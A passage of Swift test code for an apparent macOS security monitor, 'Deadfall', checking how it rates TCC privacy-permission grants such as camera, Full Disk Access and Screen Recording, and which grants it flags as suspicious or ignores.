                                app: "/Applications/zoom.us.app", signer: "BJ4HAAB9B3")
    precondition(cam?.severity == .medium && cam?.title == "zoom.us now has camera access" && cam?.detail.contains("tccd") == true, "the camera for a signed app, after a prompt")
    let odd = Engine.permission(grant("kTCCServiceAccessibility", reason: 4), by: Proc(pid: 3, exe: "/tmp/x"), app: "/Applications/A.app", signer: "ABCDE12345")
    precondition(odd?.severity == .high && odd?.detail.contains("didn't come from System Settings") == true, "a grant from somewhere odd")
    precondition(Engine.permission(grant("kTCCServiceCamera", update: 3, right: 0), by: settings, app: nil, signer: nil) == nil
                 && Engine.permission(grant("kTCCServiceCamera", right: 0), by: settings, app: nil, signer: nil) == nil
                 && Engine.permission(grant("kTCCServicePhotos"), by: settings, app: nil, signer: nil) == nil, "taking away, denying, and other permissions")
    precondition(Engine.permission(grant("kTCCServiceDeveloperTool"), by: settings, app: "/System/Applications/Utilities/Terminal.app", signer: "apple") == nil,
                 "you giving Terminal Developer Tools")
    precondition(Engine.permission(grant("kTCCServiceSystemPolicyAllFiles", reason: 4), by: Proc(pid: 4, exe: "/usr/bin/python3", platform: true),
                                   app: "/bin/bash", signer: "apple")?.severity == .high, "a script giving an Apple tool Full Disk Access")
    precondition(Engine.permission(grant("kTCCServiceSystemPolicyAllFiles", id: helperPath), by: settings, app: helperPath, signer: nil) == nil, "Deadfall's own helper")
    let unknown = Engine.permission(grant("kTCCServiceMicrophone", reason: 2), by: settings, app: nil, signer: nil)
    precondition(unknown?.severity == .medium && unknown?.detail.contains("couldn't find") == true, "an app Deadfall can't find")
    let viaEvent = e.evaluate(["process": proc("/usr/libexec/tccd", platform: true),
                               "event": ["tcc_modify": ["service": "kTCCServiceScreenCapture", "identity": "/System/Applications/Calculator.app", "identity_type": 1,
                                                        "update_type": 1, "right": 2, "reason": 3]]])
    precondition(viaEvent == nil, "Calculator, Apple's, given Screen Recording in System Settings")
    let missing = e.evaluate(["process": proc("/usr/libexec/tccd", platform: true),
                              "event": ["tcc_modify": ["service": "kTCCServiceScreenCapture", "identity": home + "/nothing-here", "identity_type": 1,
                                                       "update_type": 1, "right": 2, "reason": 3]]])
    precondition(missing?.1.rule == "permission" && missing?.0.pid == 0, "the incident names the app, not tccd")
    precondition(bundleName("/Applications/zoom.us.app/Contents/MacOS/zoom.us") == "zoom.us" && bundleName("/usr/local/bin/x") == "x")
    recentChanges = [:]; seenLines = [:]; walletTeams = [:]
}
